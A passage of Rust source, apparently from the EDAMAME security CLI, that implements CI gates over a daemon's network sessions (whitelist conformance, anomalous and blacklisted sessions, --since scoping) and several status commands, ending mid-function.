use crate::base::*;
use crate::EDAMAME_CA_PEM;
use crate::EDAMAME_CLIENT_KEY;
use crate::EDAMAME_CLIENT_PEM;
use crate::EDAMAME_TARGET;
use crate::ERROR_CODE_MISMATCH;
use crate::ERROR_CODE_PARAM;
use crate::ERROR_CODE_SERVER_ERROR;
use crate::ERROR_CODE_TIMEOUT;
use edamame_core::agentic::ConfirmationLevel;
use edamame_core::api::api_agentic::*;
use edamame_core::api::api_core::*;
use edamame_core::api::api_fim::*;
use edamame_core::api::api_flodbadd::*;
use edamame_core::api::api_metrics::*;
use edamame_core::api::api_score::*;
use edamame_core::api::api_score_history::*;
use edamame_core::api::api_score_threats::*;
use edamame_core::api::api_trust::*;
use edamame_core::api::api_visibility::*;
use flodbadd::blacklists::BlacklistsJSON;
use std::thread::sleep;
use std::time::Duration;
use tracing::{error, info, warn};

pub fn background_get_sessions(zeek_format: bool, local_traffic: bool, gates: SessionGates) -> i32 {
    get_sessions_run(
        |sessions| background_display_sessions(sessions, zeek_format, local_traffic, false),
        gates,
        &DaemonSessionReads,
        |line| eprintln!("{}", line),
    )
}

/// How long `get-sessions` waits for the capture pass it asks for before
/// its gates (`refresh_before_gates`). In the posture daemon a pass runs in
/// process: the 2 s pipeline margin, the pass in progress if any, then one
/// pass of a few seconds. 30 s holds that with room and keeps a gate step
/// from stalling: the daemon answers by then whether or not the pass ended
/// (the pass itself runs on, detached). The whitelist checks wait up to
/// 180 s because they certify what they read; this refresh only makes the
/// gates' reads fresher, and a gate that does not get it reads what the
/// last pass left, as before 2.3.5.
pub(crate) const GATE_REFRESH_BOUND_SECS: u64 = 30;

/// `get-sessions` against the daemon (`reads`): with any `--fail-on-*` gate,
/// one capture pass first (`refresh_before_gates`), then the session list
/// and the gates (`get_sessions_report_noting`). The lines the refresh and
/// the warm-up add go through `note` (stderr).
pub(crate) fn get_sessions_run(
    show_sessions: impl FnOnce(Vec<SessionInfoAPI>),
    gates: SessionGates,
    reads: &impl SessionGateReads,
    mut note: impl FnMut(&str),
) -> i32 {
    if gates.any() {
        refresh_before_gates(reads, &mut note);
    }
    let lan = reads.lan_sessions();
    get_sessions_report_noting(lan, show_sessions, gates, reads, note)
}

/// Ask the daemon for a capture pass and wait for it
/// (`refresh_capture_sessions`, `GATE_REFRESH_BOUND_SECS`), so the gates
/// read the traffic up to now and not only what the once-a-minute pass took
/// in: at the end of a CI job, its last minute. A daemon older than 2.3.5
/// does not know the call; a refusal (the capture not running, demo mode,
/// or the caller check refusing the call: the core reads it `degrading`) or
/// a pass that did not end in time leaves the sessions as the last pass
/// left them. Each is one line, and never an exit code: the gates decide.
fn refresh_before_gates(reads: &impl SessionGateReads, note: &mut impl FnMut(&str)) {
    match reads.refresh_sessions(GATE_REFRESH_BOUND_SECS) {
        Ok(()) => {}
        Err(e) if e.contains("Command not found") => note(
            "get-sessions: the daemon is older than 2.3.5 and cannot run a capture pass on demand: the gates read the sessions as its last capture pass left them (at most a minute old while the capture runs)",
        ),
        Err(e) => note(&format!(
            "get-sessions: the sessions were not refreshed before the gates ({}): the gates read them as the daemon's last capture pass left them",
            e
        )),
    }
}

/// The `--fail-on-*` gates `get-sessions` was asked to run, and where their
/// scope starts.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct SessionGates {
    pub(crate) whitelist: bool,
    pub(crate) anomalous: bool,
    pub(crate) blacklist: bool,
    /// `--since`: only the sessions active at or after it fail a gate
    /// (`crate::gate_scope`); older ones are reported as warnings. `None`:
    /// every session the daemon holds counts.
    pub(crate) since: Option<crate::gate_scope::UtcTime>,
}

impl SessionGates {
    /// Whether any `--fail-on-*` gate was asked for.
    pub(crate) fn any(&self) -> bool {
        self.whitelist || self.anomalous || self.blacklist
    }

    /// The gates of a parsed `get-sessions` command: each `--fail-on-*`
    /// flag turns on its own gate, and `--since` scopes all of them. A
    /// `--since` that is not an RFC 3339 time, or is in the future, is an
    /// error.
    pub fn from_matches(matches: &clap::ArgMatches) -> Result<Self, String> {
        Ok(SessionGates {
            whitelist: matches.get_flag("fail-on-whitelist"),
            anomalous: matches.get_flag("fail-on-anomalous"),
            blacklist: matches.get_flag("fail-on-blacklist"),
            since: matches
                .get_one::<String>("since")
                .map(|text| crate::gate_scope::parse_since(text))
                .transpose()?,
        })
    }
}

/// `get-sessions` from its parsed arguments: a `--since` that is not an RFC
/// 3339 time, or is in the future, exits `ERROR_CODE_PARAM` (3) with the
/// reason on stderr, before anything is read; otherwise `run` reports the
/// sessions with the gates and its exit code is the command's.
pub(crate) fn get_sessions_command(
    matches: &clap::ArgMatches,
    run: impl FnOnce(SessionGates) -> i32,
) -> i32 {
    match SessionGates::from_matches(matches) {
        Ok(gates) => run(gates),
        Err(e) => {
            eprintln!("{}", e);
            ERROR_CODE_PARAM
        }
    }
}

/// What the `get-sessions` gates read from the daemon besides its session
/// list: its RPC server (`DaemonSessionReads`), a fake in the tests. A status
/// says whether the daemon holds such a session at all; the sessions behind a
/// positive status are listed only to scope it (`--since`), and after the
/// status, so the list is at least as recent as the status it dates.
pub(crate) trait SessionGateReads {
    fn whitelist_conformance(&self) -> Result<bool, String>;
    /// The sessions outside the active whitelist: the capture's own list,
    /// the one its conformance is computed from.
    fn whitelist_exceptions(&self) -> Result<Vec<SessionInfoAPI>, String>;
    fn anomalous_status(&self) -> Result<bool, String>;
    fn anomalous_sessions(&self) -> Result<Vec<SessionInfoAPI>, String>;
    fn blacklisted_status(&self) -> Result<bool, String>;
    fn blacklisted_sessions(&self) -> Result<Vec<SessionInfoAPI>, String>;
    /// Whether the anomaly model still warms up (`get_analyzer_stats`):
    /// until it has trained, it judges no session.
    fn anomaly_model(&self) -> Result<AnomalyModel, String>;
    /// A capture pass now, waited for within `bound_secs`
    /// (`refresh_capture_sessions`).
    fn refresh_sessions(&self, bound_secs: u64) -> Result<(), String>;
    /// The daemon's session list (`get_lan_sessions`).
    fn lan_sessions(&self) -> Result<LANSessionsAPI, String>;
}

/// The daemon's anomaly model, as `--fail-on-anomalous` reads it.
#[derive(Debug, Clone, PartialEq)]
pub(crate) enum AnomalyModel {
    /// Still warming up (about 180 s and 200 samples after the capture
    /// starts, or after a filter change resets it): no session was judged
    /// anomalous or normal yet.
    WarmingUp {
        /// How far it is, as the daemon reports it.
        progress: String,
        /// Until when it learns, as far as that can be told
        /// (`learning_until`).
        until: String,
    },
    /// Trained: the sessions are judged.
    Ready,
}

impl AnomalyModel {
    /// The model as the daemon's analyzer reports it. An analyzer that does
    /// not run says nothing of its model: its state is unknown.
    pub(crate) fn from_stats(
        is_running: bool,
        warm_up_active: bool,
        progress: &WarmUpProgressAPI,
        now: crate::gate_scope::UtcTime,
    ) -> Result<Self, String> {
        if !is_running {
            return Err("the daemon reports that its session analyzer is not running".to_string());
        }
        if !warm_up_active {
            return Ok(AnomalyModel::Ready);
        }
        Ok(AnomalyModel::WarmingUp {
            progress: format!(
                "{:.0}%: {} s of {} s, {} of {} samples",
                progress.progress_percentage,
                progress.elapsed_seconds,
                progress.target_duration_seconds,
                progress.unique_samples_collected,
                progress.min_samples_required
            ),
            until: learning_until(progress, now),
        })
    }
}

/// Until when the anomaly model learns: its duration and its number of
/// samples must both be reached. The end of the duration is a time; when the
/// missing samples come depends on the traffic.
fn learning_until(progress: &WarmUpProgressAPI, now: crate::gate_scope::UtcTime) -> String {
    let seconds = progress
        .target_duration_seconds
        .saturating_sub(progress.elapsed_seconds);
    let samples = progress.min_samples_required;
    let ends = now
        .plus_secs(i64::try_from(seconds).unwrap_or(0))
        .to_rfc3339();
    match (seconds, progress.unique_samples_collected >= samples) {
        (0, true) => "until its next pass, within a minute or so".to_string(),
        (0, false) => format!("until it has {} samples", samples),
        (_, true) => format!("until about {}", ends),
        (_, false) => format!("until about {} and until it has {} samples", ends, samples),
    }
}

/// The daemon's RPC server.
struct DaemonSessionReads;

impl SessionGateReads for DaemonSessionReads {
    fn whitelist_conformance(&self) -> Result<bool, String> {
        rpc_get_whitelist_conformance(
            &EDAMAME_CA_PEM,
            &EDAMAME_CLIENT_PEM,
            &EDAMAME_CLIENT_KEY,
            &EDAMAME_TARGET,
        )
        .map_err(|e| e.to_string())
    }

    fn whitelist_exceptions(&self) -> Result<Vec<SessionInfoAPI>, String> {
        let answer = rpc_get_whitelist_exceptions(
            &EDAMAME_CA_PEM,
            &EDAMAME_CLIENT_PEM,
            &EDAMAME_CLIENT_KEY,
            &EDAMAME_TARGET,
        )
        .map_err(|e| e.to_string())?;
        exceptions_from_envelope(&answer)
    }

    fn anomalous_status(&self) -> Result<bool, String> {
        rpc_get_anomalous_status(
            &EDAMAME_CA_PEM,
            &EDAMAME_CLIENT_PEM,
            &EDAMAME_CLIENT_KEY,
            &EDAMAME_TARGET,
        )
        .map_err(|e| e.to_string())
    }

    fn anomalous_sessions(&self) -> Result<Vec<SessionInfoAPI>, String> {
        rpc_get_anomalous_sessions(
            &EDAMAME_CA_PEM,
            &EDAMAME_CLIENT_PEM,
            &EDAMAME_CLIENT_KEY,
            &EDAMAME_TARGET,
        )
        .map_err(|e| e.to_string())
    }

    fn blacklisted_status(&self) -> Result<bool, String> {
        rpc_get_blacklisted_status(
            &EDAMAME_CA_PEM,
            &EDAMAME_CLIENT_PEM,
            &EDAMAME_CLIENT_KEY,
            &EDAMAME_TARGET,
        )
        .map_err(|e| e.to_string())
    }

    fn blacklisted_sessions(&self) -> Result<Vec<SessionInfoAPI>, String> {
        rpc_get_blacklisted_sessions(
            &EDAMAME_CA_PEM,
            &EDAMAME_CLIENT_PEM,
            &EDAMAME_CLIENT_KEY,
            &EDAMAME_TARGET,
        )
        .map_err(|e| e.to_string())
    }

    fn anomaly_model(&self) -> Result<AnomalyModel, String> {
        let stats = rpc_get_analyzer_stats(
            &EDAMAME_CA_PEM,
            &EDAMAME_CLIENT_PEM,
            &EDAMAME_CLIENT_KEY,
            &EDAMAME_TARGET,
        )
        .map_err(|e| e.to_string())?;
        AnomalyModel::from_stats(
            stats.is_running,
            stats.warm_up_active,
            &stats.warm_up_progress,
            crate::gate_scope::UtcTime::now(),
        )
    }

    fn refresh_sessions(&self, bound_secs: u64) -> Result<(), String> {
        let answer = rpc_refresh_capture_sessions(
            bound_secs,
            &EDAMAME_CA_PEM,
            &EDAMAME_CLIENT_PEM,
            &EDAMAME_CLIENT_KEY,
            &EDAMAME_TARGET,
        )
        .map_err(|e| e.to_string())?;
        whitelist_envelope(&answer).map(|_| ())
    }

    fn lan_sessions(&self) -> Result<LANSessionsAPI, String> {
        rpc_get_lan_sessions(
            true,
            &EDAMAME_CA_PEM,
            &EDAMAME_CLIENT_PEM,
            &EDAMAME_CLIENT_KEY,
            &EDAMAME_TARGET,
        )
        .map_err(|e| e.to_string())
    }
}

/// The sessions of a `get_whitelist_exceptions` answer
/// (`{"success": true, "exceptions": [...]}`), or why there are none to
/// read. A daemon older than 2.3.5 answers a bare list, which the typed
/// client already refuses.
pub(crate) fn exceptions_from_envelope(answer: &str) -> Result<Vec<SessionInfoAPI>, String> {
    let envelope = whitelist_envelope(answer)?;
    let exceptions = envelope
        .get("exceptions")
        .cloned()
        .ok_or_else(|| "the daemon's answer carries no exception list".to_string())?;
    serde_json::from_value(exceptions)
        .map_err(|e| format!("the daemon's exception list is unreadable ({})", e))
}

/// `get-sessions` from the daemon's answers: shows the sessions of `lan`
/// (`show_sessions`: the formatted list on stdout), runs the gates asked for,
/// each with its lines on stderr, and returns the exit code (`gates_exit`: a
/// violation wins). A gate reads its status whatever the capture: a
/// blacklisted or anomalous session the daemon still holds is a violation;
/// only "none" needs a running capture to be certified. With `--since`, only
/// the sessions active at or after it count (`held_sessions_count`). A
/// session list the daemon did not answer is itself a check that could not
/// certify (exit 2 unless a gate found a violation).
#[cfg(test)]
pub(crate) fn get_sessions_report(
    lan: Result<LANSessionsAPI, String>,
    show_sessions: impl FnOnce(Vec<SessionInfoAPI>),
    gates: SessionGates,
    reads: &impl SessionGateReads,
) -> i32 {
    get_sessions_report_noting(lan, show_sessions, gates, reads, |line| {
        eprintln!("{}", line)
    })
}

/// `get_sessions_report`, with the anomaly model's warm-up line written
/// through `note` (stderr in the command).
pub(crate) fn get_sessions_report_noting(
    lan: Result<LANSessionsAPI, String>,
    show_sessions: impl FnOnce(Vec<SessionInfoAPI>),
    gates: SessionGates,
    reads: &impl SessionGateReads,
    mut note: impl FnMut(&str),
) -> i32 {
    let mut outcomes = Vec::new();
    let lan_state = match lan {
        Ok(lan) => {
            let state = (lan.whitelist.clone(), lan.is_capturing);
            show_sessions(lan.sessions);
            Some(state)
        }
        Err(e) => {
            eprintln!("Error getting LAN sessions: {}", e);
            outcomes.push(SessionGate::CannotCertify(format!(
                "the daemon did not answer the session list ({})",
                e
            )));
            None
        }
    };
    let capturing = lan_state.as_ref().map(|(_, capturing)| *capturing);
    let in_scope = match gates.since {
        Some(since) => format!(" (active since {})", since.to_rfc3339()),
        None => String::new(),
    };

    if gates.whitelist {
        let gate = match &lan_state {
            None => SessionGate::CannotCertify(
                "the active whitelist could not be read: conformance cannot be certified"
                    .to_string(),
            ),
            Some((active_whitelist, capturing)) => {
                whitelist_session_gate(active_whitelist, *capturing, gates.since, reads)
            }
        };
        let violation = match &lan_state {
            Some((active_whitelist, _)) => format!(
                "Non-conforming sessions detected (whitelist '{}'){}",
                active_whitelist, in_scope
            ),
            None => format!("Non-conforming sessions detected{}", in_scope),
        };
        outcomes.push(report_session_gate("--fail-on-whitelist", &violation, gate));
    }
    if gates.anomalous {
        // The model before the status: read after it, a model that finished
        // its warm-up in between would read as trained, and the line would
        // be missing from a pass the warm-up answered.
        let model = reads.anomaly_model();
        let gate = session_gate(
            "--fail-on-anomalous",
            "anomalous",
            capturing,
            gates.since,
            || reads.anomalous_status(),
            || reads.anomalous_sessions(),
        );
        let gate = report_session_gate(
            "--fail-on-anomalous",
            &format!("Anomalous sessions detected{}", in_scope),
            gate,
        );
        if gate == SessionGate::Clean {
            if let Some(line) = anomaly_warm_up_note(model) {
                note(&line);
            }
        }
        outcomes.push(gate);
    }
    if gates.blacklist {
        let gate = session_gate(
            "--fail-on-blacklist",
            "blacklisted",
            capturing,
            gates.since,
            || reads.blacklisted_status(),
            || reads.blacklisted_sessions(),
        );
        outcomes.push(report_session_gate(
            "--fail-on-blacklist",
            &format!("Blacklisted sessions detected{}", in_scope),
            gate,
        ));
    }
    gates_exit(&outcomes)
}

/// What `--fail-on-anomalous` adds to a pass: while the anomaly model warms
/// up it judges no session, so "no anomalous session" says nothing yet; the
/// gate still passes (exit 0) with a warning that names until when. A model
/// whose state cannot be read is said too, with the same exit. The GitHub
/// action finds the line by its start, up to "the anomaly model", and makes
/// it a warning of the job. A ready model adds nothing. A held
/// anomalous session fails the gate whatever the model, and "none" with the
/// capture off still refuses: neither adds the line.
fn anomaly_warm_up_note(model: Result<AnomalyModel, String>) -> Option<String> {
    match model {
        Ok(AnomalyModel::Ready) => None,
        Ok(AnomalyModel::WarmingUp { progress, until }) => Some(format!(
            "Warning: --fail-on-anomalous: the anomaly model is still warming up, {} ({}): no session was judged anomalous or normal yet, so passing this gate says nothing about anomalies",
            until, progress
        )),
        Err(e) => Some(format!(
            "Warning: --fail-on-anomalous: the anomaly model's warm-up state is unknown ({}): sessions may not have been judged yet",
            e
        )),
    }
}

/// The exit code of checks run together: a violation wins (1), then a
/// check that could not certify (2), then 0. The order the gates ran in
/// does not matter.
pub(crate) fn gates_exit(outcomes: &[SessionGate]) -> i32 {
    if outcomes.contains(&SessionGate::Violation) {
        ERROR_CODE_MISMATCH
    } else if outcomes
        .iter()
        .any(|outcome| matches!(outcome, SessionGate::CannotCertify(_)))
    {
        ERROR_CODE_SERVER_ERROR
    } else {
        0
    }
}

/// What one `--fail-on-*` gate made of the daemon's state.
#[derive(Debug, PartialEq)]
pub(crate) enum SessionGate {
    /// Nothing to report: no such session observed, or nothing to check.
    Clean,
    /// The daemon holds at least one such session.
    Violation,
    /// Nothing certifies the absence of such a session.
    CannotCertify(String),
}

/// `--fail-on-anomalous` and `--fail-on-blacklist`: the status is read
/// whatever the capture. The daemon keeps the blacklisted and anomalous
/// sessions it saw when the capture stops, so a positive is a violation
/// with the capture on or off; with `since`, only when one of the sessions
/// behind it was active at or after `since` (`held_sessions_count`). "None"
/// is certified only while the capture that observes the sessions runs
/// (`capturing`, `None` when its state could not be read); a status call
/// that failed certifies nothing.
pub(crate) fn session_gate(
    flag: &str,
    kind: &str,
    capturing: Option<bool>,
    since: Option<crate::gate_scope::UtcTime>,
    status: impl FnOnce() -> Result<bool, String>,
    sessions: impl FnOnce() -> Result<Vec<SessionInfoAPI>, String>,
) -> SessionGate {
    match status() {
        Ok(true) => match since {
            None => SessionGate::Violation,
            Some(scope) => {
                if held_sessions_count(flag, kind, scope, sessions()) {
                    SessionGate::Violation
                } else {
                    none_held(kind, capturing, since)
                }
            }
        },
        Ok(false) => none_held(kind, capturing, since),
        Err(e) => SessionGate::CannotCertify(format!(
            "the daemon did not answer the {} session check ({}): {} sessions cannot be ruled out",
            kind, e, kind
        )),
    }
}

/// No such session in the gate's scope: certified only while the capture
/// runs.
fn none_held(
    kind: &str,
    capturing: Option<bool>,
    since: Option<crate::gate_scope::UtcTime>,
) -> SessionGate {
    match capturing {
        Some(true) => SessionGate::Clean,
        Some(false) => SessionGate::CannotCertify(capture_off_refusal(kind, since)),
        None => SessionGate::CannotCertify(format!(
            "the capture state could not be read: no {} session{} is known, but none can be ruled out",
            kind,
            active_since(since)
        )),
    }
}

/// " active since <time>" for a scoped gate's messages, empty otherwise.
fn active_since(since: Option<crate::gate_scope::UtcTime>) -> String {
    since
        .map(|since| format!(" active since {}", since.to_rfc3339()))
        .unwrap_or_default()
}

/// Why a session check certifies "none" only with a capture (`get-sessions`
/// and the daemon's live gate): the daemon holds no such session (in the
/// gate's scope, when it has one), and no capture runs to see a new one.
pub(crate) fn capture_off_refusal(kind: &str, since: Option<crate::gate_scope::UtcTime>) -> String {
    format!(
        "the capture is not running: no {} session{} is known, but none can be ruled out",
        kind,
        active_since(since)
    )
}

/// At most this many sessions of each kind are written out per gate; the
/// rest are counted.
const MAX_LISTED_SESSIONS: usize = 10;

/// A scoped gate whose status says the daemon holds such sessions: whether
/// any counts, that is was active at or after `since` or cannot be dated.
/// The older ones are written to stderr as warnings, the ones that count
/// are listed. Whatever cannot be dated counts, as an undated finding does:
/// a list the daemon did not answer, or one that shows none of the sessions
/// the status reports.
fn held_sessions_count(
    flag: &str,
    kind: &str,
    since: crate::gate_scope::UtcTime,
    sessions: Result<Vec<SessionInfoAPI>, String>,
) -> bool {
    let since_text = since.to_rfc3339();
    let sessions = match sessions {
        Ok(sessions) if !sessions.is_empty() => sessions,
        Ok(_) => {
            eprintln!(
                "{}: the daemon reports {} sessions but lists none to tell those active since {} from older ones: they count",
                flag, kind, since_text
            );
            return true;
        }
        Err(e) => {
            eprintln!(
                "{}: the {} sessions could not be listed to tell those active since {} from older ones ({}): they count",
                flag, kind, since_text, e
            );
            return true;
        }
    };
    let scoped = crate::gate_scope::scope_sessions(sessions, since);
    for session in scoped.older.iter().take(MAX_LISTED_SESSIONS) {
        eprintln!(
            "WARNING: {}: {} {} last active before {}: it does not fail this gate.",
            flag,
            kind,
            crate::gate_scope::describe_session(session),
            since_text
        );
    }
    if scoped.older.len() > MAX_LISTED_SESSIONS {
        eprintln!(
            "WARNING: {}: {} more {} session(s) last active before {}",
            flag,
            scoped.older.len() - MAX_LISTED_SESSIONS,
            kind,
            since_text
        );
    }
    if scoped.current.is_empty() {
        eprintln!(
            "{}: all {} {} session(s) the daemon holds were last active before {}: reported as warnings, not failing this gate",
            flag,
            scoped.older.len(),
            kind,
            since_text
        );
        return false;
    }
    for session in scoped.current.iter().take(MAX_LISTED_SESSIONS) {
        eprintln!(
            "{}: {} {}",
            flag,
            kind,
            crate::gate_scope::describe_session(session)
        );
    }
    if scoped.current.len() > MAX_LISTED_SESSIONS {
        eprintln!(
            "{}: {} more {} session(s) active since {}",
            flag,
            scoped.current.len() - MAX_LISTED_SESSIONS,
            kind,
            since_text
        );
    }
    let undated = scoped.undated();
    if undated > 0 {
        eprintln!(
            "{}: {} {} session(s) carry no readable last activity: they count",
            flag, undated, kind
        );
    }
    true
}

/// `--fail-on-whitelist` in `get-sessions`. The daemon serves no whitelist
/// state without a capture (its conformance is not certified and its
/// session list is empty), so with the capture off there is no known
/// non-conforming session to read: `whitelist_gate` refuses before the read.
/// With `since`, a non-conforming answer fails only when one of the
/// sessions outside the whitelist was active at or after it.
fn whitelist_session_gate(
    active_whitelist: &str,
    capturing: bool,
    since: Option<crate::gate_scope::UtcTime>,
    reads: &impl SessionGateReads,
) -> SessionGate {
    match whitelist_gate(active_whitelist, capturing) {
        WhitelistGate::NothingToCheck => {
            eprintln!("--fail-on-whitelist: no whitelist is active in the daemon; nothing to check");
            SessionGate::Clean
        }
        WhitelistGate::CannotCertify(reason) => SessionGate::CannotCertify(reason),
        WhitelistGate::Check => match reads.whitelist_conformance() {
            Ok(true) => SessionGate::Clean,
            Ok(false) => match since {
                None => SessionGate::Violation,
                Some(since) => {
                    if held_sessions_count(
                        "--fail-on-whitelist",
                        "non-conforming",
                        since,
                        reads.whitelist_exceptions(),
                    ) {
                        SessionGate::Violation
                    } else {
                        SessionGate::Clean
                    }
                }
            },
            Err(e) => SessionGate::CannotCertify(format!(
                "the daemon did not answer the whitelist check ({}): conformance cannot be certified",
                e
            )),
        },
    }
}

/// A gate's one line on stderr, if it has one; returns the gate.
fn report_session_gate(flag: &str, violation: &str, gate: SessionGate) -> SessionGate {
    match &gate {
        SessionGate::Clean => {}
        SessionGate::Violation => eprintln!("{}", violation),
        SessionGate::CannotCertify(reason) => eprintln!("{}: {}", flag, reason),
    }
    gate
}

/// What `--fail-on-whitelist` can do with the daemon's state.
#[derive(Debug, PartialEq)]
pub(crate) enum WhitelistGate {
    /// No whitelist is active: there is nothing to check against.
    NothingToCheck,
    /// A whitelist is active but its conformance cannot be certified.
    CannotCertify(String),
    /// Check the daemon's conformance.
    Check,
}

/// Fails closed: a whitelist is certified only while the capture that
/// evaluates it runs.
pub(crate) fn whitelist_gate(active_whitelist: &str, capturing: bool) -> WhitelistGate {
    if active_whitelist.is_empty() {
        WhitelistGate::NothingToCheck
    } else if !capturing {
        WhitelistGate::CannotCertify(format!(
            "whitelist '{}' is active but the capture is not running: conformance cannot be certified",
            active_whitelist
        ))
    } else {
        WhitelistGate::Check
    }
}

/// The payload of a whitelist RPC's `{"success": ..., "error": ...}` answer,
/// or its error.
pub(crate) fn whitelist_envelope(answer: &str) -> Result<serde_json::Value, String> {
    let value: serde_json::Value = serde_json::from_str(answer)
        .map_err(|e| format!("unreadable answer from the daemon ({}): {}", e, answer))?;
    if value.get("success").and_then(|success| success.as_bool()) == Some(true) {
        Ok(value)
    } else {
        Err(value
            .get("error")
            .and_then(|error| error.as_str())
            .unwrap_or("the daemon reported a failure without a reason")
            .to_string())
    }
}

/// A daemon older than 2.0.3 answers `()` (JSON `null`) to the whitelist
/// setters, one older than 2.4.3 to the blacklist setter, which the typed
/// client cannot read as the newer envelope.
fn is_legacy_unit_answer(error: &anyhow::Error) -> bool {
    let text = error.to_string();
    text.contains("Failed to deserialize return value") && text.trim_end().ends_with("null")
}

pub fn background_display_sessions(
    sessions: Vec<SessionInfoAPI>,
    zeek_format: bool,
    local_traffic: bool,
    exceptions_only: bool,
) {
    // Get all sessions first
    let mut filtered_sessions = sessions;

    // If we only want exceptions, find the exceptions
    if exceptions_only {
        // Extract the sessions with status that aren't "Conforming"
        filtered_sessions = filtered_sessions
            .into_iter()
            .filter(|session| {
                session.is_whitelisted
                    != edamame_core::api::api_flodbadd::WhiteListStateAPI::Conforming
            })
            .collect::<Vec<_>>();
    }

    // Filter out local traffic if requested
    if !local_traffic {
        filtered_sessions = filter_global_sessions(filtered_sessions);
    }

    // Format the connections and display them
    let formatted_sessions = if zeek_format {
        format_sessions_zeek(filtered_sessions)
    } else {
        format_sessions_log(filtered_sessions)
    };

    // Display the sessions
    for session in formatted_sessions.iter() {
        println!("{}", session);
    }
}

pub fn background_get_exceptions(zeek_format: bool, local_traffic: bool) -> i32 {
    let lan = rpc_get_lan_sessions(
        true,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    )
    .map_err(|e| e.to_string());
    get_exceptions_report(
        lan,
        // Display only exceptions
        |sessions| background_display_sessions(sessions, zeek_format, local_traffic, true),
        |line| eprintln!("{}", line),
    )
}

/// `get-exceptions` from the daemon's session list answer: shows the
/// sessions outside the whitelist (`show_exceptions`) and returns 0; it has
/// no fail flag (the gate is `get-sessions --fail-on-whitelist`). With the
/// capture off the daemon checked no session against the whitelist: its
/// empty list must not read as "no exception", so one line on stderr
/// (`note`) says so, as `get-sessions` does for its gates.
pub(crate) fn get_exceptions_report(
    lan: Result<LANSessionsAPI, String>,
    show_exceptions: impl FnOnce(Vec<SessionInfoAPI>),
    mut note: impl FnMut(&str),
) -> i32 {
    match lan {
        Ok(lan) => {
            if !lan.is_capturing {
                note("get-exceptions: the capture is not running: no session was checked against the whitelist");
            }
            show_exceptions(lan.sessions);
            0
        }
        Err(e) => {
            note(&format!("Error getting LAN sessions: {}", e));
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_get_threats_info() -> i32 {
    match rpc_get_score(
        false,
        false,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(score) => {
            println!(
                "Threat model name: {}, date: {}, signature: {}",
                score.model_name, score.model_date, score.model_signature
            );
            0
        }
        Err(e) => {
            eprintln!("Error getting threats info: {}", e);
            return ERROR_CODE_SERVER_ERROR;
        }
    }
}

/// Why the connection status could not be read. A refused connection is a
/// background process that does not run; any other error keeps its text.
fn connection_status_error(error: &anyhow::Error) -> String {
    let refused = error.chain().any(|cause| {
        cause
            .downcast_ref::<std::io::Error>()
            .is_some_and(|io| io.kind() == std::io::ErrorKind::ConnectionRefused)
    });
    if refused {
        "No background process is running.".to_string()
    } else {
        format!("Error getting connection status: {}", error)
    }
}

pub fn background_get_status() -> i32 {
    use std::io::{self, Write};

    // Helper to write to stdout, ignoring broken pipe errors (when output is piped)
    fn write_stdout(s: &str) -> io::Result<()> {
        let stdout = io::stdout();
        let mut handle = stdout.lock();
        match writeln!(handle, "{}", s) {
            Ok(_) => Ok(()),
            Err(e) if e.kind() == io::ErrorKind::BrokenPipe => Ok(()),
            Err(e) => Err(e),
        }
    }

    match rpc_get_connection(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(status) => {
            let _ = write_stdout("Connection status:");
            let _ = write_stdout(&status.to_string());

            // Also display agentic status if available
            match rpc_agentic_get_auto_processing_status(
                &EDAMAME_CA_PEM,
                &EDAMAME_CLIENT_PEM,
                &EDAMAME_CLIENT_KEY,
                &EDAMAME_TARGET,
            ) {
                Ok(agentic_status) => {
                    let _ = write_stdout("AI Assistant:");
                    let _ = write_stdout(&format!(
                        "  - Mode: {}",
                        format_agentic_mode(agentic_status.mode)
                    ));
                    let _ =
                        write_stdout(&format!("  - Interval: {}s", agentic_status.interval_secs));
                    let _ = write_stdout(&format!(
                        "  - Enabled: {}",
                        if agentic_status.enabled { "yes" } else { "no" }
                    ));
                    if let Some(ref last_run) = agentic_status.last_run {
                        let _ = write_stdout(&format!("  - Last run: {}", last_run));
                    }
                    if let Some(ref next_run) = agentic_status.next_run {
                        let _ = write_stdout(&format!("  - Next run: {}", next_run));
                    }
                }
                Err(_) => {
                    // Agentic status not available (might not be running in background mode)
                }
            }

            0
        }
        Err(e) => {
            eprintln!("{}", connection_status_error(&e));
            return ERROR_CODE_SERVER_ERROR;
        }
    }
}

pub fn background_get_last_report_signature() -> i32 {
    let signature = match rpc_get_last_report_signature(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(signature) => signature,
        Err(e) => {
            eprintln!("Error getting last reported signature: {}", e);
            return ERROR_CODE_SERVER_ERROR;
        }
    };
    println!("{}", signature);
    0
}

pub fn background_get_device_info() -> i32 {
    let info = match rpc_get_device_info(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(info) => info,
        Err(e) => {
            eprintln!("Error getting device information: {}", e);
            return ERROR_CODE_SERVER_ERROR;
        }
    };
    println!("Device information from the background process:");
    println!("{}", info);
    0
}

/// What the Hub's last answer to a report means for a wait for the connection.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ReportAnswer {
    /// No error: connected and reporting.
    Accepted,
    /// A later report can pass with nothing changed on this device.
    Retry,
    /// The same report is refused again until something changes.
    Refused,
}

/// Reads the connection status's error code and reason.
///
/// - `InvalidSignature`, `NonExistentDevice`: the Hub has not caught up with
///   the device yet.
/// - `InputValidationFailed` names the field the Hub refused, as
///   `InputValidationFailed (field)`. `headers/signature` is the time of the
///   request, outside the Hub's window: the clock of a CI runner, and each
///   report is signed again. Any other field is the report's content, which
///   the next report repeats. Without a field it can be either: retried.
/// - Every other code needs a person.
fn report_answer(error_code: &str, error_reason: &str) -> ReportAnswer {
    match error_code {
        "None" | "" => ReportAnswer::Accepted,
        "InvalidSignature" | "NonExistentDevice" => ReportAnswer::Retry,
        "InputValidationFailed" => {
            let field = error_reason
                .split_once("InputValidationFailed (")
